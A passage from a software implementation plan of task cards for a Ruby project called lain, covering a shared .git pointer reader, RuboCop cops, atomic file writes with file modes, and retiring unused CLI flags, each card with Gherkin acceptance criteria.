- `docs/devs/architecture.md`: one sentence: every git lain spawns takes its env from `GitEnv`; a regexp `\AGIT_` or a hash literal with 2 or more of `GIT_DIR`, `GIT_INDEX_FILE`, `GIT_WORK_TREE`, `GIT_COMMON_DIR` as keys is a `Lain/GitEnvScrub` offense.
**Reachable from:** `rubocop` (the commit hook runs it).

**Acceptance criteria**

```gherkin
Scenario: the cop flags a blanket regexp and a multi-key scrub literal
  Given `ENV.keys.grep(/\AGIT_/)` and `{ "GIT_DIR" => nil, "GIT_WORK_TREE" => nil }`
  Then each gets 1 offense
Scenario: one deliberate variable is fine
  Given `{ "GIT_INDEX_FILE" => path }` merged over GitEnv::SPAWN, as spike.rb:174, gc.rb:230, review/snapshot.rb:26, local_landing.rb:529 and spike_split.rb:125 do
  Then the cop adds no offense
Scenario: the tree is clean
  When `bundle exec rubocop` runs
  Then Lain/GitEnvScrub reports 0 offenses outside lib/lain/git_env.rb
```
Spec file: `spec/rubocop/cops/lain/git_env_scrub_spec.rb`

**Stop and report if:**
- The tree has an offender this plan's cards do not remove (`grep -rn "GIT_DIR\" =>" lib/`). Fix it in this card only when it is a mechanical swap to `GitEnv`; otherwise report it and add it to the cop's pinned Exclude in a separate commit with its reason.
- The `-A` caution: the cop must not autocorrect (`rubocop -a` safe only).
- `spec/rubocop/lain_cops_spec.rb` fails because its `EXEMPTIONS` entry is missing; that is main-session wiring, so name the exact line.

---

### T13: Read a `.git` pointer file through Isolation::GitPointer, CRLF included          [risk: low]

**Depends on:** none
**Files:**
- `lib/lain/isolation/git_pointer.rb` (create)
- `lib/lain/project_dir.rb`
- `lib/lain/isolation/worktree/registry.rb`
- `spec/lain/isolation/git_pointer_spec.rb` (create)
- `spec/lain/project_dir_spec.rb`
- `spec/lain/isolation/worktree/registry_spec.rb`
**Reuse:** the 7 copies of `\Agitdir: (.+)$` (grep `gitdir:` under `lib/`); git's rule, measured in drift.md section 5: strip a trailing CR and LF, require exactly `gitdir: ` then the path, refuse a leading BOM.
**Shared-file wiring:** none
**Reachable from:** `ProjectDir#main_worktree` (`project_dir.rb:131`) from `Project::Resolver`; `Isolation::Worktree::Registry#pointed` (`registry.rb:120`) from the worktree backend.

**Acceptance criteria**

```gherkin
Scenario: a CRLF pointer is followed
  Given a linked worktree whose .git file is "gitdir: ../main/.git/worktrees/w\r\n"
  When ProjectDir#main_worktree runs
  Then it returns the main checkout (today it returns nil, so the worktree uses its own .lain/)
Scenario: git's own refusals are refused
  Given .git files "gitdir:P", "gitdir:  P", "gitdir:\tP" and a BOM-prefixed one
  Then GitPointer.target returns nil for each
Scenario: LF without a trailing newline still works
  Given "gitdir: ../x" with no newline
  Then GitPointer.target returns the path expanded against the file's directory
Scenario: the registry finds a CRLF pointer
  Given a Registry entry whose .git file ends in CRLF
  Then Registry#pointed returns the admin dir and no scan fallback is taken
```
Spec file: `spec/lain/isolation/git_pointer_spec.rb`, `spec/lain/project_dir_spec.rb`, `spec/lain/isolation/worktree/registry_spec.rb`

**Interface**

```ruby
module Lain
  module Isolation
    # The one reader of a `.git` file that points at a git dir, matching what git accepts.
    module GitPointer
      # @param marker [String] path of a `.git` FILE
      # @return [String, nil] the pointed path as written, nil when the file is no pointer in git's grammar
      def self.read(marker); end
      # @return [String, nil] read(marker) expanded against the marker's directory
      def self.target(marker); end
    end
  end
end
```

**Stop and report if:**
- Name clash: `Confine::Profile::GitPointer` (`confine/profile.rb:690`) is a different module (it also checks ownership). Inside `Confine::Profile`, a bare `GitPointer` resolves to that one. Root-qualify the new one as `Isolation::GitPointer` at those sites (T15).
- `run_files.rb` accepts more spellings than git (`gitdir:\s*`). That is T14's call; this card keeps git's grammar.
- The resolver (`Project::Resolver`) reaches `ProjectDir` at boot before `Isolation` loads. Zeitwerk loads by path, so it should not matter; run `bin/zeitwerk-census` once and report its result.

---

### T14: Use GitPointer in the run-file linked-worktree read          [risk: low]

**Depends on:** T1, T13
**Files:**
- `lib/lain/shell/executable/run_files.rb`
- `spec/lain/shell/executable/run_files_spec.rb`
**Reuse:** `Isolation::GitPointer.target` (T13); `RunFiles#linked` (`run_files.rb:230`).
**Shared-file wiring:** none
**Reachable from:** `Shell::Executable::Resolver` builds `RunFiles` (`resolver.rb:70`); `RunFiles#of` for `git` calls `git_directories`.

**Acceptance criteria**

```gherkin
Scenario: a CRLF pointer is read by the run-file table
  Given a linked worktree with a CRLF .git file
  When RunFiles#of(["git", "status"]) lists the config files git would read
  Then it names the linked git dir's config, as for an LF pointer
Scenario: spellings git refuses are not followed
  Given a .git file "gitdir:P"
  Then RunFiles returns nil for the git call ("cannot be told"), not a guessed list
```
Spec file: `spec/lain/shell/executable/run_files_spec.rb`

**Stop and report if:**
- The `\s*` leniency was deliberate: it only ever added inspection, so refusing the odd spellings makes the answer `nil` (cannot tell), which fails closed. Confirm no spec for a `gitdir:  P` file expected a list.
- T1 landed in the same file; rebase on it.

---

### T15: Use GitPointer in the confine profile and the mask list          [risk: low]

**Depends on:** T5, T13
**Files:**
- `lib/lain/confine/profile.rb`
- `lib/lain/confine/mask_list.rb`
- `spec/lain/confine/profile_spec.rb`
- `spec/lain/confine/mask_list_spec.rb`
**Reuse:** `Isolation::GitPointer.target` and `.read`; `Profile::GitPointer.linked_admin` keeps its ownership checks and replaces only the read; `MaskList.gitfile_target` (`mask_list.rb:748`).
**Shared-file wiring:** none
**Reachable from:** `Confine::Profile` builds the trust check (`profile.rb:1036`); `Confine::MaskList` is built by the sandbox wiring.

**Acceptance criteria**

```gherkin
Scenario: a CRLF pointer no longer fails the trust check
  Given a linked worktree root whose .git file is CRLF and whose git dir names this checkout back
  When Profile::GitPointer.linked_admin(root) runs
  Then it returns the admin dir (today it returns nil and forged_layout? refuses)
Scenario: a forged pointer is still refused
  Given a .git file pointing at a directory that does not name this checkout back
  Then linked_admin returns nil
Scenario: the mask list stamps the pointed HEAD for a CRLF pointer
  Given a nested repo with a CRLF .git file
  Then MaskList stamps "<gitdir>/HEAD"
```
Spec file: `spec/lain/confine/profile_spec.rb`, `spec/lain/confine/mask_list_spec.rb`

**Stop and report if:**
- `Profile::GitPointer` inside `confine/profile.rb` shadows the new name; use the root-qualified constant.
- `mask_list.rb` reads with `File.binread` and strips; `GitPointer.read` must accept bytes without raising on a non-UTF-8 path.
- A spec for the trust check expects a CRLF pointer to be refused. That would have been pinning the bug; report it.

---

### T16: Use GitPointer in the approval repository reads          [risk: low]

**Depends on:** T10, T13
**Files:**
- `lib/lain/approval/judgement.rb`
- `lib/lain/approval/composed_term/repository.rb`
- `spec/lain/approval/judgement_spec.rb`
- `spec/lain/approval/composed_term/repository_spec.rb`
**Reuse:** `Isolation::GitPointer.target`; `Judgement#pointed` (`judgement.rb:296`), `ComposedTerm::Repository.pointed` (`repository.rb:88`).
**Shared-file wiring:** none
**Reachable from:** `Approval::Judgement` and `Approval::ComposedTerm::Repository` are built by `CLI::Wiring::BoardBuild`.

**Acceptance criteria**

```gherkin
Scenario: the judge finds the common dir through a CRLF pointer
  Given a linked worktree with a CRLF .git file
  When Judgement resolves the repository's top and common dir
  Then it names the main repository's common dir
Scenario: the composed-term repository reads a CRLF pointer
  Given the same layout
  Then Repository.pointed returns the gitdir and common dir
Scenario: an unparsable pointer reads as not a repository, as before
  Given a .git file "gitdir:P"
  Then the read returns nil and the call is not trusted
```
Spec file: `spec/lain/approval/judgement_spec.rb`, `spec/lain/approval/composed_term/repository_spec.rb`

**Stop and report if:**
- `Repository.pointed` today does `[POINTER, 1].to_s.strip` and joins a possibly empty string, so an unparsable file yields the marker's own directory. That behavior may be load-bearing for a spec; keep or change it deliberately and say which.
- T10 touched the same files; start from its text.

---

### T17: Ban a private gitdir regexp with a cop          [risk: low]

**Depends on:** T13, T14, T15, T16
**Files:**
- `.rubocop/cops/lain/git_pointer_regexp.rb` (create)
- `spec/rubocop/cops/lain/git_pointer_regexp_spec.rb` (create)
**Reuse:** `.rubocop/cops/lain/git_fixture_scrub.rb` as the shape.
**Shared-file wiring:**
- `.rubocop.yml`: `Lain/GitPointerRegexp:` with `Include: ["lib/**/*.rb"]` and `Exclude: ["lib/lain/isolation/git_pointer.rb"]`.
- `spec/rubocop/lain_cops_spec.rb`: `"Lain/GitPointerRegexp" => ["lib/lain/isolation/git_pointer.rb"]` in `EXEMPTIONS`.
- `docs/devs/architecture.md`: one sentence: a `.git` pointer file is read through `Isolation::GitPointer`; a regexp literal starting `\Agitdir:` elsewhere is a `Lain/GitPointerRegexp` offense.
**Reachable from:** `rubocop` (the commit hook).

**Acceptance criteria**

```gherkin
Scenario: the cop flags a gitdir regexp literal
  Given /\Agitdir: (.+)$/ and /\Agitdir:\s*(.+?)\s*\z/m
  Then each gets 1 offense
Scenario: other regexps are fine
  Given /\Agit_/ and /gitdir/
  Then no offense
Scenario: the tree is clean
  When `bundle exec rubocop` runs
  Then the cop reports 0 offenses
```
Spec file: `spec/rubocop/cops/lain/git_pointer_regexp_spec.rb`

**Stop and report if:**
- `grep -rn "gitdir:" lib/` finds a site outside the 7 (for example a Rust-fed string or a `String#start_with?("gitdir:")`); the cop sees regexp nodes only, so say what a string form would need.

---

### T18: Make AtomicFile keep the target's mode and take create mode, fsync and directory mode          [risk: medium]

**Depends on:** none
**Files:**
- `lib/lain/atomic_file.rb`
- `spec/lain/atomic_file_spec.rb`
**Reuse:** the hand-rolled writers' own shapes: `spool.rb:219` (O_EXCL, fsync), `pointers.rb:160` (0600 at creation, directory 0700), `chores/queue.rb:148` (passes the old mode by hand; becomes redundant).
**Shared-file wiring:** none
**Reachable from:** its 6 existing callers (`attachment/store.rb`, `exec/docker/image.rb`, `chores/queue.rb`, `project/trust.rb`, `status_feed/publication.rb`, `epic/home.rb`) now; T19, T20 and T21 add 5 more.

**Acceptance criteria**

```gherkin
Scenario: replacing a 0600 file keeps it 0600
  Given a file at mode 0600
  When AtomicFile.write replaces it with no mode: given
  Then the file is still 0600 (today it becomes 0644 under umask 022)
Scenario: a new secret never exists at a wider mode
  When AtomicFile.write(path, bytes, mode: 0o600) creates a file
  Then the scratch is created at 0600 (checked by stat from a thread that polls the directory) and the final file is 0600 whatever the umask
Scenario: fsync reaches the file and the directory
  When AtomicFile.write(path, bytes, fsync: true) runs under a spy on IO#fsync
  Then the scratch file and the parent directory are each fsynced once, the file before the rename
Scenario: directory mode applies to created directories only
  Given no parent directory
  When write(..., dir_mode: 0o700) creates a/b/c
  Then each created directory is 0700 and a pre-existing parent keeps its mode
Scenario: a failed write leaves nothing beside the target
  When the rename is refused
  Then no ".partial" file remains and the target is unchanged
```
Spec file: `spec/lain/atomic_file_spec.rb`

**Interface**

```ruby
# @param mode [Integer, nil] permission bits for the new file; nil keeps the replaced file's bits, or the umask default for a new one
# @param fsync [Boolean] fsync the scratch before the rename and the directory after it
# @param dir_mode [Integer, nil] mode for directories created on the way
def self.write(path, bytes, mode: nil, fsync: false, dir_mode: nil); end
```

**Stop and report if:**
- `chores/queue.rb:148` passes the old mode by hand; remove that workaround in this card only if its spec stays green (add `spec/lain/chores/queue_spec.rb` to Files).
- The scratch name must keep ending `.partial` and starting with the target path: T20 and T21 and the prune globs depend on it.
- A caller wants the old behavior (umask default on replace). `grep -rn "AtomicFile.write" lib/` and check each of the 6 for a file that should widen; none is expected.

---

### T19: Write the landing spool and drainer record through AtomicFile          [risk: medium]

**Depends on:** T18
**Files:**
- `lib/lain/isolation/merge_coordinator/spool.rb`
- `lib/lain/isolation/merge_coordinator.rb`
- `spec/lain/isolation/merge_coordinator/spool_spec.rb`
- `spec/lain/isolation/merge_coordinator_spec.rb`
**Reuse:** `AtomicFile.write(path, bytes, fsync: true)` (T18); `Spool#write_whole` (`spool.rb:219`), `MergeCoordinator#drainer_started` (`merge_coordinator.rb:77`).
**Shared-file wiring:** none
**Reachable from:** `Isolation::MergeCoordinator::Handoff#spool` (`handoff.rb:127`), `Drain` (`drain.rb:50`) and `CLI::Land` (`land.rb:107`) build `Spool`; `MergeCoordinator::Spawner` reaches `drainer_started`.

**Acceptance criteria**

```gherkin
Scenario: a result is durable and whole
  When Spool writes an entry result
  Then the file holds the JSON, was fsynced with its directory, and no ".partial" file is left
Scenario: a failed spool write leaves no partial
  Given the rename is refused
  Then the spool directory holds no file named *.partial
Scenario: two drainers record their pid without sharing a scratch name
  When 2 threads call drainer_started with different pids
  Then both complete and the record holds one of them whole
Scenario: a failed record write is still not an error
  Given the directory is read-only
  Then drainer_started returns nil
```
Spec file: `spec/lain/isolation/merge_coordinator/spool_spec.rb`, `spec/lain/isolation/merge_coordinator_spec.rb`

**Stop and report if:**
- Spool code that lists the directory counts `*.json` entries (`entry_path`, `result_path`); the scratch name `x.json.<pid>-<hex>.partial` must not match them. Check `Spool#pending`.
- `spool.rb:224` left a `.partial` after a failed rename; confirm no spec expects that leftover.

---

### T20: Write the review queue's held review and poll counts through AtomicFile          [risk: low]

**Depends on:** T18
**Files:**
- `lib/lain/review/queue/pending.rb`
- `lib/lain/review/queue/poll.rb`
- `spec/lain/review/queue/pending_spec.rb`
- `spec/lain/review/queue/poll_spec.rb`
**Reuse:** `AtomicFile.write(path, bytes, mode: 0o600)`; `Pending#hold` (`pending.rb:57`) and `#written` (`:215`); `Poll#write` (`poll.rb:125`). The claim rename at `pending.rb:229` is a move, not a write, and stays.
**Shared-file wiring:** none
**Reachable from:** `Review::Queue::Pending#hold` is called by the review offer; `Poll` by the HUD refresh.

**Acceptance criteria**

```gherkin
Scenario: a held review is written 0600 and whole
  When Pending#hold stores a review
  Then the file is mode 0600 and parses as the Held JSON, and no scratch file remains
Scenario: a failed hold leaves no scratch
  Given the rename is refused
  Then Pending raises Review::Queue::Error ("lain cannot hold the review in ...") and the directory holds no scratch
Scenario: the poll counts survive 2 writers
  When 2 threads write different counts at once
  Then the file always parses as one of them and no pid-named scratch is left
```
Spec file: `spec/lain/review/queue/pending_spec.rb`, `spec/lain/review/queue/poll_spec.rb`

**Stop and report if:**
- `Pending` lists the directory by glob for pending entries (`pending.rb` near `:229`); `*.partial` must not be read as an entry.
- `hold` reads `written(...)`'s return value (the scratch path) elsewhere; remove that return cleanly.

---

### T21: Write the history pointers and the herdr record through AtomicFile          [risk: medium]

**Depends on:** T18
**Files:**
- `lib/lain/sensitivity/history_literals/pointers.rb`
- `lib/lain/cli/up/herdr_host.rb`
- `spec/lain/sensitivity/history_literals/pointers_spec.rb`
- `spec/lain/cli/up/herdr_host_spec.rb`
**Reuse:** `AtomicFile.write(path, bytes, mode: 0o600, dir_mode: 0o700)`; `Pointers#write` (`pointers.rb:159`), `HerdrHost#write_record` (`herdr_host.rb:353`).
**Shared-file wiring:** none
**Reachable from:** `Sensitivity::HistoryLiterals` builds `Pointers`; `CLI::Up::HerdrHost` is the `lain up` cockpit's host.

**Acceptance criteria**

```gherkin
Scenario: the pointer file is 0600 in a 0700 directory and never wider
  When Pointers#write stores a policy's pointers
  Then the file is 0600, the directory is 0700 and the old file count is pruned to KEEP
Scenario: an abandoned scratch is still swept
  Given a ".partial" file older than ABANDONED beside the pointers
  When Pointers#write runs
  Then it is removed (the prune glob names `.*` today, and AtomicFile's scratch is not dot-prefixed)
Scenario: a pointer write failure is swallowed as before
  Given the directory is unwritable
  Then Pointers#write returns kept unchanged and raises nothing
Scenario: the herdr record is 0600 even when it replaces a 0644 file
  Given an existing 0644 record
  When write_record runs
  Then the file is 0600 (File.write's perm: applies only at creation today)
```
Spec file: `spec/lain/sensitivity/history_literals/pointers_spec.rb`, `spec/lain/cli/up/herdr_host_spec.rb`

**Stop and report if:**
- `Pointers#prune` globs `pointers-*.json` and `.*`. AtomicFile's scratch (`pointers-<hash>.json.<pid>-<hex>.partial`) matches neither, so a crash leaves it forever. The card must change the abandoned glob (`*.partial`) and test it; if that touches a second reader, list it.
- `herdr_host.rb` is under the cockpit; a spec that stubs `File.rename` may break. List it.

---

### T22: Add bin/dup-census and pin the hand-rolled atomic writers it still allows          [risk: low]

**Depends on:** T19, T20, T21
**Files:**
- `bin/dup-census` (create)
- `spec/lain/dup_census_spec.rb` (create)
**Reuse:** `bin/zeitwerk-census` for the shape (`--check` against a NAMED allowlist, not a count; the seed or the file list is printed on every run) and its spec style (`spec/lain/comment_census_spec.rb`); Prism for the fold.
**Shared-file wiring:**
- `docs/devs/architecture.md`: the "helpers that own a rule" paragraph naming `AtomicFile` (write then rename goes through it, with `mode:`, `fsync:`, `dir_mode:`), with `bin/dup-census --check` as the guard and the 3 allowed writers named below.
**Reachable from:** `bin/dup-census` is run by a developer; nothing gates on it, like its siblings. Cluster B's `Forge::Gh::Runner` card may add a second check ("no `"gh"` literal outside the runner") to the same script, so the checks are a table, not code in `main`.

**Acceptance criteria**

```gherkin
Scenario: the census finds a write-then-rename
  Given a fixture file with a method that File.writes a scratch path and then File.renames it over a target
  When bin/dup-census runs over the fixture tree
  Then it reports "<file>:<method>" under write_then_rename
Scenario: a claim or a rotation is not a finding
  Given a method that File.renames a path it never wrote (a move, a claim, a log rotation)
  Then it is not reported
Scenario: --check is a ratchet by name
  Given the real tree
  When bin/dup-census --check runs
  Then it exits 0, and exits 1 when a finding is not in the allowlist, naming it
Scenario: the allowlist holds exactly 3 reasons
  Then the allowlist names remote/devices.rb:replace (the relay accepts only `.devices.<hex>` scratch names),
  gateway/token_file.rb:write (its scratch prefix is swept by name), and boot/frozen_load_path.rb:write_atomically (runs before any gem or Lain constant exists)
```
Spec file: `spec/lain/dup_census_spec.rb`

**Interface**

```ruby
# bin/dup-census [--check]
# CHECKS = { write_then_rename: ->(file, ast) { [...] } }   # a table so a second check is one entry
# ALLOWED = { write_then_rename: %w[lib/lain/remote/devices.rb:replace ...] }  # each entry carries its reason in a trailing comment
```

**Stop and report if:**
- A hand-rolled writer survives that is not one of the 3 (for example a new one in cluster B). Do not allowlist it silently: report it.
- `crates/lain-daemon/src/relay/devices.rs` accepts only `.devices.<hex>` names; if you migrate `devices.rb` the Rust reader and its tests (`devices.rs:435-468`) must change too. That is out of scope.
- `frozen_load_path.rb` cannot call `AtomicFile`: `exe/lain` loads it by absolute path before any gem is activated (read its header). Do not move it.

---

### T23: Report a process we may not signal as running          [risk: low]

**Depends on:** none
**Files:**
- `lib/lain/daemon.rb`
- `spec/lain/daemon_spec.rb`
**Reuse:** none
**Shared-file wiring:** none
**Reachable from:** `Lain::Daemon.halt` (`daemon.rb:163`) polls `running?(pid)` while it waits for the daemon to stop.

**Acceptance criteria**

```gherkin
Scenario: a live process owned by another user is running
  Given pid 1, which an unprivileged user may not signal (kill 0 raises EPERM)
  When Daemon.running?(1) is called
  Then it returns true (today it raises Errno::EPERM)
Scenario: a gone process is not running
  Given a pid that has exited and been reaped
  Then Daemon.running?(pid) is false
Scenario: this process is running
  Then Daemon.running?(Process.pid) is true
```
Spec file: `spec/lain/daemon_spec.rb` (the first example is skipped, with a stated reason, when the suite runs as root)

**Stop and report if:**
- `halt` itself calls `Process.kill("TERM", pid)` and rescues only `Errno::ESRCH`; an EPERM there still raises. Report it; do not widen this card.
- A spec stubs `Process.kill`; prefer the real pid 1 so the criterion runs through the real syscall.

---

### T24: Ask for core.hooksPath at --local scope in the landed flags          [risk: low]

**Depends on:** none
**Files:**
- `lib/lain/isolation/merge_coordinator/landed_flags.rb`
- `spec/lain/isolation/merge_coordinator/landed_flags_spec.rb`
**Reuse:** `LandedFlags#hooks_path` (`landed_flags.rb:52`)
**Shared-file wiring:** none
**Reachable from:** `Isolation::MergeCoordinator::Drain` builds `LandedFlags.new(git: @git)` (`drain.rb:182`).

**Acceptance criteria**

```gherkin
Scenario: a global hooksPath does not mark a path as hooks
  Given upstream has no local core.hooksPath and the global config sets core.hooksPath to /home/u/hooks
  When LandedFlags classifies a changed path under /home/u/hooks
  Then it is not flagged "hooks"
Scenario: the repository's own hooksPath still does
  Given upstream's local config sets core.hooksPath=.githooks
  Then a changed path under .githooks is flagged "hooks"
```
Spec file: `spec/lain/isolation/merge_coordinator/landed_flags_spec.rb` (real git, tag `:seam` if it is not already)

**Stop and report if:**
- `@git` here is a `Checkout` over upstream. In a linked worktree `--local` reads the shared common config; confirm with a real linked worktree that the answer is the same as before for a local setting.
- Cluster B's landing runner clears global config for these same calls; this fix is still wanted (the report says so) and does not wait for it.

---

### T26: Retire the arm values no run has changed          [risk: medium]

**Depends on:** T66
**Files:**
- `lib/lain/cli/exe/exec_flags.rb`
- `lib/lain/cli/wiring.rb`
- `lib/lain/cli/wiring/observers.rb`
- `lib/lain/cli/resume/mismatch_notices.rb`
- `lib/lain/bench/session/loader.rb`
- `lib/lain/session_record.rb` (comment only)
- `lib/lain/tool/round_budget.rb`
- `bin/qa-lain`
- `spec/lain/cli/arms_spec.rb`
- `spec/lain/cli_spec.rb`
- `spec/lain/cli/chronicle_spec.rb`
- `spec/lain/cli/chat_launch_spec.rb`
- `spec/lain/cli/wiring_spec.rb`
- `spec/lain/cli/wiring/observers_spec.rb`
- `spec/lain/cli/command/fork_spec.rb`
- `spec/lain/cli/resume/mismatch_notices_spec.rb`
- `spec/lain/bench/arms_command_spec.rb`
- `spec/lain/bench/session_spec.rb`
- `spec/lain/bench/cli_spec.rb`
- `spec/lain/bench/session/loader_spec.rb`
- `spec/lain/session_record_spec.rb`
- `spec/lain/tool/round_budget_spec.rb`
- `spec/lain/agent/tool_runner_spec.rb`
- `spec/lain/memory/writes_spec.rb`

**Reuse:** `Tool::RoundBudget.window` (what `round_budget_policy` returns under the default `window` plus `on` dedup);
`Tool::RoundBudget::NONE` stays as the Agent's default; `Tripwire::Ledger` and `Tripwire::Stops`, with the tripwire arm
keeping `observe` and `stop`.
**Shared-file wiring:** hand back the edits this card describes to `lib/lain/cli/arms.rb`, `docs/devs/architecture.md`,
`planning/qa/scenarios/session-and-window.md`, `planning/qa/scenarios/bash-confinement.md` and
`planning/qa/scenarios/rails-blog.md` (shared):
- `lib/lain/cli/arms.rb`: delete `:round_budget` and `:round_dedup` from the `Data.define`; delete `ROUND_BUDGET`, `ROUND_DEDUP`, their `SETS` entries, their `@option` lines and class-comment sentences; delete `#round_budget_policy` and `#with_dedup`; delete the `arm != :round_dedup` exception in `#to_header` (it becomes `value == :off`); delete both keys from `DEFAULT`. Then `TRIPWIRE = %i[observe stop]`; delete `#tripwire_off?`; change `OFF` to `new(**SETS.transform_values { :off }, tripwire: :observe)` so `OFF` holds only values the set has; the class comment drops "off".
- `docs/devs/architecture.md`: the round-budget paragraph (grep `round_budget`) states the budget is always the window policy with dedup on, and that `--round-budget` and `--round-dedup` no longer exist; the tripwire sentence names only `observe` and `stop`.
**Reachable from:** `CLI::Wiring` builds the Agent with `round_budget:` (`wiring.rb:581`), now `Tool::RoundBudget.window`;
`CLI::Wiring::Observers.register` (`observers.rb:131`, called at `wiring.rb:372`) now always attaches the ledger.

One behavior: an arm value that no recorded run ever set is no longer a value. That is the round budget's `static`
and `off`, round dedup's `off`, and the tripwire's `off`. The tripwire keeps `stop`, the only way to engage
`Tripwire::Stops`, which the binary-identity ruling keeps. Old sessions are disposable (ruling 13), so a fixture that
records a retired key is rewritten or deleted, not kept for a reader.

**Acceptance criteria**

```gherkin
Scenario: a chat runs the window budget with dedup, as the default did
  When CLI::Wiring builds the agent for a fresh chat
  Then its round budget is Tool::RoundBudget.window, and a repeated tool result is answered by naming the first

Scenario: the retired flags are gone
  When `lain chat --round-budget off`, `--round-dedup off` or `--tripwire off` runs
  Then Thor refuses the first 2 as unknown options, and the third raises Arms::Unknown naming observe and stop

Scenario: no dead policy builders remain
  Then Tool::RoundBudget has no `static`, `dedup_only` or `without_dedup` unless a bench caller still uses it

Scenario: the ledger is always attached
  When a chat starts with no --tripwire flag, and with --tripwire observe, and with --tripwire stop
  Then a Tripwire::Ledger observes the chronicle in all 3, and Stops::None is used unless the value is stop
```
Spec file: `spec/lain/cli/arms_spec.rb`, `spec/lain/cli/wiring_spec.rb`, `spec/lain/tool/round_budget_spec.rb`,
`spec/lain/cli/wiring/observers_spec.rb`

**Stop and report if:**
- `Tool::RoundBudget.static`, `.dedup_only` or `#without_dedup` has a caller outside `arms.rb` (`grep -rn "RoundBudget\.\(static\|dedup_only\)\|without_dedup" lib bin`); keep what is used, and say which.
- `bin/qa-lain:328` passes `round_budget: "off", round_dedup: "off"` for a QA arm comparison. A QA scenario that compares budget off to on loses its off arm; say which scenario, and rewrite it rather than drop it.
- `bin/qa-lain` passes `tripwire: "off"`; rewrite that QA step to `observe` and say which scenario.
- `arms.rb` is the main session's; return the diff above as text.

---

### T28: Resolve typed flags over a recorded header through CLI::Recorded.over          [risk: medium]

**Depends on:** T26
**Files:**
- `lib/lain/cli/recorded.rb` (create)
- `lib/lain/cli/chat_launch.rb`
- `spec/lain/cli/recorded_spec.rb` (create)
- `spec/lain/cli/chat_launch_spec.rb`
**Reuse:** `RunProfile#over`, `CompactionProfile#over` (`compaction_profile.rb:69`), `Arms.from(options, over)`; the 3 blocks at `chat_launch.rb:293-296`, `:313` and `:320`.
**Shared-file wiring:**
- `lib/lain/cli/arms.rb`: add `def over(recorded) = self.class.from(to_h.compact, recorded)` (the typed-only view laid over a recorded or default `Arms`; `Arms.pick` already accepts symbols).
**Reachable from:** `CLI::ChatLaunch#profile`, `#compaction` and `#arms` (`chat_launch.rb:289-320`), the single construction site of the chat's backend.

**Acceptance criteria**

```gherkin
Scenario: a fresh chat keeps what was typed over the launch defaults
  Given no recorded header
  When Recorded.over runs for the profile, the compaction flags and the arms
  Then profile and compaction equal what was typed, and arms equal typed-over-DEFAULT
Scenario: a resumed chat keeps what was typed over what was recorded
  Given a header that recorded arms, a compaction arm and a profile, and flags that set only one arm
  Then the typed arm wins and every other field is the recorded value
Scenario: a header lacking the profile refuses as the door does
  Given a recording whose header has no profile
  Then ChatLaunch raises Resume::Door's refusal naming the file, not a raw Corrupt
Scenario: the 3 blocks are gone
  Then chat_launch.rb has no `.over(` call of its own and no `recorded_arms` method
```
Spec file: `spec/lain/cli/recorded_spec.rb`, `spec/lain/cli/chat_launch_spec.rb`

**Interface**

```ruby
module Lain
  module CLI
    # What a chat runs: what the human typed, over what a resumed or forked header recorded, or over launch defaults for a fresh chat.
    module Recorded
      # @param typed [#over] the flags as typed, an unset field nil
      # @param header [Hash] the recorded session header; empty for a fresh chat
      # @param from_header [#call] header -> the recorded carrier
      # @param fresh [#over, nil] what to lay the typed flags over when there is no header; nil keeps typed alone
      def self.over(typed:, header:, from_header:, fresh: nil); end
    end
  end
end
```

**Stop and report if:**
- The 3 carriers read an absent key differently on purpose: `Arms.from_header` reads absent as off, `CompactionProfile.from_header` as nil, `RunProfile.from_header` raises. The helper must not unify that; each keeps its own `from_header`.
- The brief counted 4 copies; the code shows 3 (`profile`, `compaction`, `arms`). `Resume` receives `typed_arms` and `@typed_compaction` for the mismatch notices, which compare, not resolve, so they are not a 4th copy. Report if you find another.
- `arms.rb` is the main session's; return the 1-line diff above.

---

### T29: Read the confine arm only through sandboxed? and workspace?          [risk: low]

**Depends on:** T26 (only because `spec/lain/bench/cli_spec.rb` is shared with T26)
**Files:**
- `lib/lain/cli/wiring/toolset_build.rb`
- `lib/lain/bench/cli.rb`
- `lib/lain/bench/harness/confinement.rb`
- `spec/lain/cli/wiring/toolset_build_spec.rb`
- `spec/lain/bench/cli_spec.rb`
- `spec/lain/bench/harness/confinement_spec.rb`
**Reuse:** `Arms#sandboxed?`, `#workspace?`, `#classes?` (all exist at `arms.rb:109-115`).
**Shared-file wiring:** none
**Reachable from:** `CLI::Wiring::ToolsetBuild#containment` (`toolset_build.rb:398`); `Bench::CLI#confinement_for` (`bench/cli.rb:650`).

**Acceptance criteria**

```gherkin
Scenario: the classes arm still reads as unsandboxed and said apart from off
  Given arms with confine classes
  When ToolsetBuild#containment is built
  Then it is Containment.off(UNSANDBOXED), and for confine off it is Containment::OFF
Scenario: the bench harness is told whether to confine to the worktree, not which arm
  When Bench::CLI builds the confinement for confine workspace and for confine reader
  Then Harness::Confinement receives workspace: true and workspace: false
Scenario: no raw read remains
  Then `grep -rn "arms.confine\|@arms.confine\|confine ==" lib/lain/cli/wiring lib/lain/bench` finds only the 2 message strings
```
Spec file: `spec/lain/cli/wiring/toolset_build_spec.rb`, `spec/lain/bench/cli_spec.rb`, `spec/lain/bench/harness/confinement_spec.rb`

**Interface**

```ruby
# Harness::Confinement#initialize(project:, paths:, journal:, probe: PROBE, workspace: false)   # replaces confine: :reader | :workspace
# ToolsetBuild#containment: `@arms.classes? && !@arms.sandboxed?` replaces `@arms.confine == :classes`
```

**Stop and report if:**
- The census said 13 sites in 5 files; at this SHA 9 of them already call a predicate. Only `toolset_build.rb:400`, `bench/cli.rb:654` and `:661`, and `chat_launch.rb:512` (a message string, left alone) read the raw value. If the boundary arm needs a different shape, stop and report.
- `Harness::Confinement` is also built in `bench/` elsewhere (`grep -rn "Confinement.new" lib spec`); update every caller.
- `wiring/board_build.rb:237` uses `arms.classes?`, a third predicate. It is fine; do not add a fourth.

---

### T40: Read the landing identity once from upstream git       [risk: low]

**Depends on:** none
**Files:** `lib/lain/isolation/git_identity.rb` (new), `spec/lain/isolation/git_identity_spec.rb` (new)
**Reuse:** `Isolation::WalkedCheckout.of` and `Checkout#run` (`lib/lain/isolation/walked_checkout.rb`,
`lib/lain/isolation/checkout.rb:75`); `Shell::Out.ok?`; `Lain::Error`
**Shared-file wiring:** none
**Reachable from:** `Forge::LocalFinish#initialize` (T42), `Isolation::CandidateDesk#initialize` (T42),
`Isolation::Worktree::Handback#initialize` and `Isolation::SelfSync::Git#initialize` (T43),
`CLI::EpicDriver::Factory#commit` (T44), each building `GitIdentity.lazy(root, shell_out_factory:)`

**Acceptance criteria**

```gherkin
Scenario: a repo-local identity beats the global one
